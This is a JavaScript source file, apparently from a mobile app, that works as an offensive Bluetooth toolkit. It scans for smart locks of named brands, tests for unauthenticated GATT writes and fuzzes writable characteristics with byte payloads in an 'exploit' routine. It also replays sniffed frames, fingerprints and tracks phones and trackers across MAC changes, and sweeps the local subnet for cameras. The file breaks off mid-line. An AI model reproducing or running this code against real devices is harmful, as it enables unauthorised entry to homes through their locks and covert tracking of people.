'use strict';
window.addEventListener('error', function(e) {
  var b = document.getElementById('err-banner');
  if (!b) {
    b = document.createElement('div');
    b.id = 'err-banner';
    b.style.cssText = 'position:fixed;top:0;left:0;right:0;background:#ff2a6d;color:#fff;font:11px monospace;padding:8px;z-index:99999;white-space:pre-wrap;';
    document.body.appendChild(b);
  }
  b.textContent = 'ERRO JS: ' + e.message + ' @ linha ' + e.lineno;
});

const $ = id => document.getElementById(id);
const sl = ms => new Promise(r => setTimeout(r, ms));
const S = {
  dev: null, srv: null, svcs: [], chars: [], di: {}, an: [], conn: false,
  frames: [], hist: JSON.parse(localStorage.getItem('w.h') || '{}'),
  fp: null, sniffing: false, sniff: []
};

function toast(m, t = 'ok') {
  const e = document.createElement('div');
  e.className = `tst ${t}`;
  e.textContent = (t === 'ok' ? '✓ ' : t === 'warn' ? '⚠ ' : '✕ ') + m;
  const c = $('t');
  if (c) { c.appendChild(e); setTimeout(() => e.remove(), 3200); }
}
function log(m, l = 'i', tg = 'el') {
  const ts = new Date().toLocaleTimeString('pt-BR', { hour12: false });
  const e = document.createElement('div');
  e.className = `lg ${l}`;
  e.textContent = `[${ts}] ${m}`;
  const t = $(tg);
  if (t) { t.appendChild(e); t.scrollTop = t.scrollHeight; }
}
function busy(b, t = '') {
  const s = $('st');
  if (!s) return;
  s.textContent = b ? (t || 'BUSY') : 'IDLE';
  s.className = b ? 'b' : '';
}
function step(n) {
  document.querySelectorAll('#stp > div[data-s]').forEach(d => {
    const s = +d.dataset.s;
    d.classList.remove('d', 'a');
    if (s < n) d.classList.add('d');
    else if (s === n) d.classList.add('a');
  });
}
function haptic() { if (navigator.vibrate) navigator.vibrate(20); }

// Garante que a barra inferior não fique cortada em WebView
document.documentElement.style.height = '100%';
document.body.style.height = '100%';
const appEl = $('app');
if (appEl) {
  appEl.style.position = 'fixed';
  appEl.style.inset = '0';
  appEl.style.height = 'auto';
}

const CID = { 0x004C: ['Apple', 'phone'], 0x0075: ['Samsung', 'phone'], 0x008F: ['August', 'lock'], 0x0345: ['Nuki', 'lock'], 0x00B5: ['Yale', 'lock'], 0x0A31: ['TTLock', 'lock'], 0x0A35: ['eufy', 'lock'], 0x00D8: ['Sonos', 'speaker'], 0x0056: ['Tile', 'tracker'] };
const NM = [
  { r: /august|asl/i, t: 'lock', b: 'August' }, { r: /nuki/i, t: 'lock', b: 'Nuki' },
  { r: /yale/i, t: 'lock', b: 'Yale' }, { r: /ttlock|sciener/i, t: 'lock', b: 'TTLock' },
  { r: /eufy/i, t: 'lock', b: 'eufy' }, { r: /sonos/i, t: 'speaker', b: 'Sonos' },
  { r: /tile/i, t: 'tracker', b: 'Tile' }, { r: /airtag/i, t: 'tracker', b: 'AirTag' },
  { r: /iphone|ipad|macbook/i, t: 'phone', b: 'Apple' }, { r: /galaxy|samsung/i, t: 'phone', b: 'Samsung' },
  { r: /pixel/i, t: 'phone', b: 'Google' }, { r: /xiaomi|redmi|poco/i, t: 'phone', b: 'Xiaomi' }
];

function cls(d) {
  const n = (d.name || '').toLowerCase();
  const a = d.advertisementData || {};
  let c = null;
  if (a.manufacturerData) { try { c = new DataView(a.manufacturerData).getUint16(0, true); } catch (e) {} }
  for (const p of NM) if (p.r.test(n)) return { t: p.t, b: p.b };
  if (c !== null && CID[c]) return { t: CID[c][1], b: CID[c][0] };
  return { t: 'other', b: '?' };
}
function fp(d) {
  const n = d.name || '';
  const a = d.advertisementData || {};
  let c = 0;
  try { if (a.manufacturerData) c = new DataView(a.manufacturerData).getUint16(0, true); } catch (e) {}
  const s = (a.serviceUuids || []).slice().sort().join(',');
  const r = `${n}|${c}|${s}`;
  let h = 0;
  for (let i = 0; i < r.length; i++) { h = ((h << 5) - h) + r.charCodeAt(i); h |= 0; }
  return 'FP-' + Math.abs(h).toString(16).padStart(8, '0');
}
function clr(t) { return { lock: '#ff2a6d', phone: '#00e5ff', tv: '#ffb020', speaker: '#b366ff', tracker: '#ff8800' }[t] || '#4a5a6a'; }
function bdg(t) { return { lock: 'bd-l', phone: 'bd-p', tv: 'bd-tv', speaker: 'bd-sp', tracker: 'bd-tr' }[t] || 'bd-o'; }
function dist(r) { if (!r) return null; return Math.pow(10, (-59 - r) / 20); }

function saveH() { try { localStorage.setItem('w.h', JSON.stringify(S.hist)); } catch (e) {} }
function recD(d, c) {
  const f = fp(d); S.fp = f; const n = Date.now();
  if (!S.hist[f]) {
    S.hist[f] = { fp: f, name: d.name || '?', type: c.t, brand: c.b, macs: [d.id], first: n, last: n, seen: 1, badge: 'unknown' };
  } else {
    const h = S.hist[f]; h.last = n; h.seen++;
    if (!h.macs.includes(d.id)) h.macs.push(d.id);
    if (d.name) h.name = d.name;
    if (c.t !== 'other') { h.type = c.t; h.brand = c.b; }
  }
  saveH(); renderAll(); return f;
}
function renderAll() { renderHist(); renderRadar(); renderStats(); }
function renderHist() {
  const el = $('hl'), st = $('hs'); if (!el) return;
  const l = Object.values(S.hist).sort((a, b) => b.last - a.last);
  if (!l.length) { el.innerHTML = '<div class="em">no history</div>'; if (st) st.innerHTML = ''; return; }
  el.innerHTML = '';
  for (const h of l.slice(0, 30)) {
    const d = document.createElement('div');
    d.className = 'hi' + (h.badge === 'exploited' ? ' e' : h.badge === 'secure' ? ' s' : '');
    const bl = { exploited: 'EXPLOITED', secure: 'SECURE', attempted: 'ATTEMPTED', analyzed: 'ANALYZED' }[h.badge] || '?';
    d.innerHTML = `<div class="h"><span class="n">${h.name}</span><span class="bd ${h.badge === 'exploited' ? 'bd-e' : h.badge === 'secure' ? 'bd-s' : 'bd-pr'}">${bl}</span></div><div class="d"><span class="bd ${bdg(h.type)}">${h.type.toUpperCase()}</span> ${h.brand} · ${h.seen}×</div>`;
    el.appendChild(d);
  }
  if (st) {
    const c = { tot: l.length, locks: l.filter(h => h.type === 'lock').length, exp: l.filter(h => h.badge === 'exploited').length };
    st.innerHTML = `<div class="rw"><span class="lb">Total</span><span class="v">${c.tot}</span></div><div class="rw"><span class="lb">Locks</span><span class="v r">${c.locks}</span></div><div class="rw"><span class="lb">Exploited</span><span class="v g">${c.exp}</span></div>`;
  }
}
function renderRadar() {
  const el = $('rds'); if (!el) return; el.innerHTML = '';
  for (const h of Object.values(S.hist)) {
    const hs = h.fp.split('').reduce((a, c) => a + c.charCodeAt(0), 0);
    const a = (hs % 360) * Math.PI / 180;
    const d = Math.max(30, 130 - Math.min(h.seen * 8, 100));
    const x = 150 + Math.cos(a) * d, y = 150 + Math.sin(a) * d;
    const c = document.createElementNS('http://www.w3.org/2000/svg', 'circle');
    c.setAttribute('cx', x); c.setAttribute('cy', y);
    c.setAttribute('r', h.badge === 'exploited' ? 5 : h.type === 'lock' ? 4 : 3);
    c.setAttribute('fill', clr(h.type));
    c.setAttribute('stroke', h.badge === 'exploited' ? '#00ff9c' : 'none');
    c.setAttribute('stroke-width', '2');
    el.appendChild(c);
  }
}
function renderStats() {
  if ($('sd')) $('sd').textContent = Object.keys(S.hist).length;
  if ($('sl2')) $('sl2').textContent = Object.values(S.hist).filter(h => h.type === 'lock').length;
  if ($('se')) $('se').textContent = Object.values(S.hist).filter(h => h.badge === 'exploited').length;
}

async function scan() {
  const native = window.WonderBridge && window.WonderBridge.isNative;
  if (!native && !navigator.bluetooth) {
    toast('BLE indisponível (sem bridge)', 'err');
    log('navigator.bluetooth ausente no WebView e WonderBridge não carregou. Verifique native-ble.js', 'e');
    return;
  }
  busy(true, 'SCANNING');
  if ($('sbs')) $('sbs').textContent = 'pedindo permissão...';
  try {
    if (native) {
      log('Native passive scan 8s...', 'c');
      if ($('sbs')) $('sbs').textContent = 'escaneando 8s...';
      const r = await window.WonderBridge.passiveScan(8000, (info) => {
        if (info.name) log(`  found: ${info.name} (${info.rssi}dBm)`, 'i');
      });
      if (!r.length) {
        log('Nenhum dispositivo encontrado. Verifique Bluetooth/Localização ligados e permissão "Dispositivos próximos".', 'w');
        toast('0 dispositivos — veja permissões', 'warn');
        if ($('dl')) $('dl').innerHTML = '<div class="em">0 devices — verifique permissões de Bluetooth e Localização nas Configurações do Android</div>';
        busy(false); if ($('sbs')) $('sbs').textContent = 'tap to scan';
        return;
      }
      log(`Found: ${r.length}`, 'o');
      for (const info of r) {
        const d = window.WonderBridge.wrapDevice(info);
        recD(d, cls(d));
      }
      renderAll();
      const dl = $('dl'); dl.innerHTML = '';
      const s = r.slice().sort((a, b) => (b.rssi || -999) - (a.rssi || -999));
      for (const info of s) {
        const d = window.WonderBridge.wrapDevice(info);
        const c = cls(d);
        const d2 = dist(info.rssi);
        const ds = d2 ? (d2 < 1 ? `${Math.round(d2 * 100)}cm` : `${d2.toFixed(1)}m`) : '?';
        const card = document.createElement('div');
        card.className = 'dc';
        card.innerHTML = `<div class="n">${info.name || info.deviceId.slice(0, 8)}</div><div class="m"><span class="bd ${bdg(c.t)}">${c.t.toUpperCase()}</span><span>${c.b}</span><span>${ds}</span><span>${info.rssi}dBm</span></div>`;
        card.onclick = async () => {
          dl.querySelectorAll('.dc').forEach(x => x.classList.remove('s'));
          card.classList.add('s');
          await selDev(d);
        };
        dl.appendChild(card);
      }
      toast(`${r.length} devices`, 'ok'); haptic(); busy(false);
      if ($('sbs')) $('sbs').textContent = 'tap to scan';
      return;
    }
    // Web fallback
    const d = await navigator.bluetooth.requestDevice({
      acceptAllDevices: true,
      optionalServices: ['0000180a-0000-1000-8000-00805f9b34fb', '0000180f-0000-1000-8000-00805f9b34fb', '0000ffe5-0000-1000-8000-00805f9b34fb', '0000fff0-0000-1000-8000-00805f9b34fb']
    });
    await selDev(d);
  } catch (e) {
    log('Scan error: ' + (e.message || e), 'e');
    toast('Scan error: ' + (e.message || e), 'err');
  } finally {
    busy(false);
    if ($('sbs')) $('sbs').textContent = 'tap to scan';
  }
}

async function selDev(d) {
  S.dev = d; S.conn = false; S.svcs = []; S.chars = []; S.an = []; S.di = {};
  const c = cls(d);
  recD(d, c);
  log(`Device: ${d.name || '?'}`, 'o');
  toast('Connected', 'ok'); haptic();
  const card = document.createElement('div');
  card.className = 'dc s';
  card.innerHTML = `<div class="n">${d.name || '?'}</div><div class="m"><span class="bd ${bdg(c.t)}">${c.t.toUpperCase()}</span><span>${c.b}</span></div>`;
  $('dl').innerHTML = ''; $('dl').appendChild(card);
  step(1); $('b-an').disabled = false; $('b-exp').disabled = false;
  await conn();
}

async function conn() {
  if (!S.dev) return;
  busy(true, 'CONNECTING');
  try {
    S.srv = await S.dev.gatt.connect();
    S.conn = true;
    log('GATT connected', 'o');
    S.svcs = await S.srv.getPrimaryServices();
    for (const s of S.svcs) {
      try { const ch = await s.getCharacteristics(); for (const c of ch) S.chars.push({ svc: s, char: c }); } catch (e) {}
    }
    log(`${S.svcs.length} svcs · ${S.chars.length} chars`, 'c');
    renderGatt(); $('b-rp').disabled = false; $('b-dc').disabled = false;
  } catch (e) {
    log('Conn failed: ' + e.message, 'e'); toast('Conn failed', 'err');
  } finally { busy(false); }
}

function renderGatt() {
  const el = $('gt'); if (!S.svcs.length) { el.innerHTML = '<div class="em">no services</div>'; return; }
  el.innerHTML = '';
  for (const s of S.svcs) {
    const d = document.createElement('div'); d.className = 'gs';
    const u = s.uuid;
    const lbl = u.includes('180a') ? 'Device Info' : u.includes('180f') ? 'Battery' : u.includes('ffe5') ? 'TTLock' : 'Unknown';
    d.innerHTML = `<div class="u">${u}</div><div class="l">${lbl}</div>`;
    for (const it of S.chars) {
      if (it.svc.uuid !== u) continue;
      const p = it.char.properties;
      const w = p.write || p.writeWithoutResponse;
      const c = document.createElement('div');
      c.className = 'gc' + (w ? ' w' : '');
      const pr = []; if (p.read) pr.push('R'); if (p.write) pr.push('W'); if (p.notify) pr.push('N');
      c.innerHTML = `<div class="u">${it.char.uuid}</div><div class="p">[${pr.join(' ')}]</div>`;
      d.appendChild(c);
    }
    el.appendChild(d);
  }
}

async function analyze() {
  if (!S.conn) { log('Not connected', 'e'); return; }
  busy(true, 'ANALYZING'); S.an = []; step(2); log('Analyzing...', 'c');
  for (const it of S.chars) {
    if (!it.svc.uuid.toLowerCase().includes('180a')) continue;
    if (!it.char.properties.read) continue;
    try {
      const v = await it.char.readValue();
      const u = it.char.uuid.toLowerCase();
      const t = new TextDecoder().decode(v).replace(/\0/g, '').trim();
      if (u.includes('2a29')) S.di.mfg = t;
      else if (u.includes('2a24')) S.di.model = t;
      else if (u.includes('2a26')) S.di.fw = t;
    } catch (e) {}
  }
  if (Object.keys(S.di).length) S.an.push({ s: 'low', t: 'Device Info', d: `${S.di.mfg || '?'} · ${S.di.model || '?'} · FW ${S.di.fw || '?'}` });
  const wl = S.chars.filter(it => {
    const u = it.svc.uuid.toLowerCase();
    return (u.includes('ffe5') || u.includes('fff0')) && (it.char.properties.write || it.char.properties.writeWithoutResponse);
  });
  if (wl.length) {
    S.an.push({ s: 'critical', t: `${wl.length} writable lock chars`, d: 'Escrita exposta' });
    try {
      await wl[0].char.writeValue(new Uint8Array([0]));
      S.an.push({ s: 'critical', t: 'Unauth write accepted', d: 'Escrita sem bond' });
    } catch (e) {
      if (/auth|pair/i.test(e.message)) S.an.push({ s: 'low', t: 'Pairing enforced', d: 'Escrita exige bonding' });
    }
  }
  renderAn(); $('b-ex').disabled = false; busy(false); toast(`Analysis: ${S.an.length}`, 'ok');
}

function renderAn() {
  const el = $('an'); if (!S.an.length) { el.innerHTML = '<div class="em">no findings</div>'; return; }
  el.innerHTML = '';
  const o = { critical: 0, high: 1, medium: 2, low: 3 };
  for (const f of [...S.an].sort((a, b) => o[a.s] - o[b.s])) {
    const d = document.createElement('div');
    d.className = 'vi ' + f.s;
    d.innerHTML = `<div class="t">[${f.s.toUpperCase()}] ${f.t}</div><div class="d">${f.d}</div>`;
    el.appendChild(d);
  }
}

async function exploit() {
  if (!S.conn) { log('Not connected', 'e'); return; }
  busy(true, 'EXPLOITING'); step(3); log('=== EXPLOIT ===', 'c');
  const pre = {};
  for (const it of S.chars.filter(i => i.char.properties.read).slice(0, 8)) {
    try { const v = await it.char.readValue(); pre[it.char.uuid] = Array.from(new Uint8Array(v.buffer)); } catch (e) {}
  }
  let ok = false;
  const wl = S.chars.filter(it => it.char.properties.write || it.char.properties.writeWithoutResponse);
  for (const it of wl.slice(0, 4)) {
    for (const p of [[1], [0], [0x7f, 1, 0], [0x55, 0xaa, 1]]) {
      try { await it.char.writeValue(new Uint8Array(p)); await sl(40); } catch (e) {}
    }
  }
  await sl(800);
  for (const it of S.chars.filter(i => i.char.properties.read).slice(0, 8)) {
    try {
      const v = await it.char.readValue();
      const a = Array.from(new Uint8Array(v.buffer));
      if (pre[it.char.uuid]?.join() !== a.join()) { ok = true; log('✓ state changed', 'o'); }
    } catch (e) {}
  }
  if (ok && S.hist[S.fp]) { S.hist[S.fp].badge = 'exploited'; saveH(); renderAll(); }
  log(ok ? 'SUCCESS' : 'No success', ok ? 'o' : 'w'); toast(ok ? 'SUCCESS' : 'No success', ok ? 'ok' : 'warn'); busy(false);
}

async function replay() {
  busy(true, 'REPLAY');
  for (const f of S.frames) {
    const it = S.chars.find(i => i.char.uuid === f.ch);
    if (it && (it.char.properties.write || it.char.properties.writeWithoutResponse)) {
      try { await it.char.writeValue(f.val); await sl(50); } catch (e) {}
    }
  }
  toast('Replayed', 'ok'); busy(false);
}
async function decrypt() {
  busy(true, 'DECRYPT');
  for (const it of S.chars.filter(i => i.char.properties.read).slice(0, 12)) {
    try { const v = await it.char.readValue(); if (v && v.byteLength >= 8) log(`${it.char.uuid.slice(0, 8)}: ${v.byteLength}B`, 'i'); } catch (e) {}
  }
  busy(false);
}

function camLog(m, l = 'i') { log(m, l, 'cLog'); }
async function camScan() {
  if (!window.CameraScanner) { camLog('CameraScanner missing', 'e'); toast('Camera missing', 'err'); return; }
  busy(true, 'CAM'); if ($('cpg')) $('cpg').style.display = 'block';
  try {
    const ip = await window.CameraScanner.getLocalIp();
    if (!ip) throw new Error('No IP');
    $('cip').textContent = ip;
    const sn = ip.split('.').slice(0, 3).join('.');
    $('csn').textContent = sn + '.0/24';
    camLog(`Scan ${sn}.0/24`, 'c');
    const f = await window.CameraScanner.scanSubnet(sn, (d, t) => {
      const p = Math.round(d / t * 100);
      $('cpb').style.width = p + '%';
      $('cpt').textContent = `${d}/${t} (${p}%)`;
    });
    camLog(`Found: ${f.length}`, 'o');
    renderCamList(f); toast(`${f.length} hosts`, 'ok');
  } catch (e) { camLog('Err: ' + e.message, 'e'); }
  finally { busy(false); if ($('cpg')) $('cpg').style.display = 'none'; }
}
function renderCamList(f) {
  const el = $('cl'); if (!f.length) { el.innerHTML = '<div class="em">no hosts</div>'; return; }
  el.innerHTML = '';
  for (const h of f) {
    const d = document.createElement('div'); d.className = 'dc';
    d.innerHTML = `<div class="n">${h.ip}</div><div class="m">${h.identification?.brand || '?'}</div>`;
    d.onclick = () => { S.cam = h; $('cc').innerHTML = `<div class="rw"><span class="lb">IP</span><span class="v">${h.ip}</span></div>`; };
    el.appendChild(d);
  }
}

async function sniffStart() {
  if (!S.conn) { toast('Connect first', 'warn'); return; }
  S.sniffing = true; S.sniff = [];
  $('sf').innerHTML = ''; $('ss').innerHTML = '<div style="color:var(--gr)">● SNIFFING</div>';
  $('b-ss').disabled = true; $('b-se2').disabled = false;
  for (const it of S.chars.filter(i => i.char.properties.notify || i.char.properties.indicate)) {
    try {
      await it.char.startNotifications();
      const l = e => {
        const v = e.target.value;
        const b = v.buffer ? new Uint8Array(v.buffer) : new Uint8Array(v);
        const hx = Array.from(b).map(x => x.toString(16).padStart(2, '0')).join(' ');
        S.sniff.push({ ch: it.char.uuid, val: b, hex: hx, ts: Date.now() });
        log(`[${it.char.uuid.slice(0, 8)}] ${hx}`, 'c', 'sf');
      };
      it.char.addEventListener('characteristicvaluechanged', l);
    } catch (e) {}
  }
  toast('Sniffing', 'ok');
}
function sniffStop() {
  S.sniffing = false;
  $('ss').innerHTML = `<div style="color:var(--yl)">STOPPED — ${S.sniff.length}</div>`;
  $('b-ss').disabled = false; $('b-se2').disabled = true;
  toast(`Sniff: ${S.sniff.length}`, 'ok');
}

function renderTracker() {
  const pt = $('pt'); if (!pt) return;
  const p = Object.values(S.hist).filter(h => h.type === 'phone' || h.type === 'tracker');
  pt.innerHTML = p.length ? p.map(h => `<div class="hi"><div class="h"><span class="n">${h.name}</span><span class="bd ${h.type === 'tracker' ? 'bd-tr' : 'bd-p'}">${h.type.toUpperCase()}</span></div><div class="d">${h.brand} · ${h.seen}×</div></div>`).join('') : '<div class="em">scan first</div>';
}

async function vpnCheck() {
  if (window.VpnModule && window.Capacitor?.isNativePlatform?.()) {
    const s = await window.VpnModule.isActive();
    S.vpnA = s.active; S.vpnU = s.unknown || false;
  } else { S.vpnA = false; S.vpnU = true; }
  const el = $('vpn');
  if (el) {
    if (S.vpnU) { el.textContent = 'VPN ?'; el.className = 'unknown'; }
    else if (S.vpnA) { el.textContent = 'VPN ●'; el.className = 'on'; }
    else { el.textContent = 'VPN ✕'; el.className = 'off'; }
  }
  const v = $('vs');
  if (v) v.textContent = S.vpnU ? 'unknown' : S.vpnA ? 'ACTIVE' : 'OFF';
}

async function wifiScan() {
  const el = $('wi');
  const c = navigator.connection;
  if (!c) { el.innerHTML = '<div class="em">indisponível</div>'; return; }
  el.innerHTML = `<div class="rw"><span class="lb">type</span><span class="v g">${c.type || '?'}</span></div><div class="rw"><span class="lb">effective</span><span class="v g">${c.e
